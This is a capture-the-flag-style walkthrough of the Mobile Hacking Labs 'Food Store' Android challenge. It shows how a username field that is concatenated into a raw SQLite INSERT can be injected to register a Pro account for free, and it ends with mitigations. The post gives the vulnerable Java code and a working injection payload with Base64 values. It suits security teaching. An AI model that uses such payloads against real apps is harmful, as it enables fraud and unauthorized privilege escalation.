---
title: "Food Store - Mobile Hacking Labs (SQL Injection → Pro Account)"
published: 2026-01-18
description: "A full walkthrough of the Mobile Hacking Labs Food Store challenge: the signup flow concatenates the username into a raw INSERT, so a crafted username injects its own VALUES list and registers a Pro account (isPro=1) for free - with a Base64 twist to keep login working."
image: "/img/certs/mhl/food-store.jpg"
tags: [android, mobile-hacking-lab, mhl, sql-injection, sqlite, privilege-escalation, reverse-engineering]
category: "mobile"
chain: ["Raw INSERT concatenation", "Username SQL injection", "Inject isPro=1", "Free Pro account"]
draft: false
---

## The challenge

Food Store is a Mobile Hacking Labs challenge. The target app is `com.mobilehackinglab.foodstore`, and the mission is to register as a **Pro** user, bypassing the normal purchase flow. The app stores users in a local SQLite database, and the signup path builds its SQL by string concatenation - a textbook **SQL injection**, this time used for client-side privilege escalation.

Tools: **jadx-gui** for the static review, and the app's own signup form to deliver the payload. (The manifest also has `android:debuggable="true"`, which makes dynamic poking easy, though we do not even need it here.)

## Reading the code in jadx-gui

Open the APK in **jadx-gui** and follow signup into `DBHelper.addUser()`. The username is concatenated straight into an `INSERT`, and `isPro` is hardcoded to `0`:

```java
// DBHelper.addUser(User)
String sql = "INSERT INTO users (username, password, address, isPro) VALUES ('"
    + Username + "', '" + encodedPassword + "', '" + encodedAddress + "', 0)";
db.execSQL(sql);
```

Two details matter. First, `Username` is placed into the SQL with **no escaping or parameter binding**, and `db.execSQL()` runs whatever string results. Second, `password` and `address` are **Base64-encoded** before insertion, and login (`getUserByUsername()`) **Base64-decodes** them again - so any value we inject for those columns must be valid Base64 or login will fail.

## The vulnerability

- The signup SQL is built by **concatenation** and run with `execSQL()` - classic SQL injection via the `username` field.
- `isPro` is set client-side to `0`, but injecting our own `VALUES(...)` lets us set it to `1`.
- Because login decodes the stored `password`/`address` from Base64, our injected values for those columns must be Base64 too.

## Building the payload

The original statement is:

```text
INSERT INTO users (username, password, address, isPro) VALUES ('<Username>', '<encodedPassword>', '<encodedAddress>', 0)
```

We close the original `VALUES` early inside `username`, supply our own row with `isPro = 1`, and comment out the rest. Supplying **Base64** password/address keeps login happy (`eA==` = `x`, `eQ==` = `y`):

```text
Username:  attacker', 'eA==','eQ==',1); --
Password:  x
Address:   y
```

The resulting SQL effectively becomes:

```sql
INSERT INTO users (username, password, address, isPro)
VALUES ('attacker', 'eA==','eQ==',1); -- ', '<encodedPassword>', '<encodedAddress>', 0)
```

so the row `attacker / Base64("x") / Base64("y") / isPro=1` is created, and everything after `--` is a comment.

## Running it

No tooling beyond the app:

1. Open **Signup**.
2. **Username:** `attacker', 'eA==','eQ==',1); --`
3. **Password:** `x`  ·  **Address:** `y`
4. Tap **Sign Up** → toast: `User Registered Successfully`.
5. Open **Login** → username `attacker`, password `x`.

The account logs in and shows the **Pro-only** features - a paid tier obtained for free, no purchase and no server involvement. (If you inject a non-Base64 password/address, login throws on `Base64.decode()`; that is the one gotcha the Base64 values above avoid.)

## Mitigations

- **Use parameterised queries** (`ContentValues` + `db.insert()`, or `SQLiteStatement` with `bindString()`), never string concatenation.
- **Do not let the client decide `isPro`.** Entitlements must be verified server-side or through a secure purchase flow, not written by the app into a local DB.
- **Do not store passwords as Base64** - use a salted hash (Argon2 / bcrypt / PBKDF2).
- **Disable `android:debuggable="true"`** in production builds.
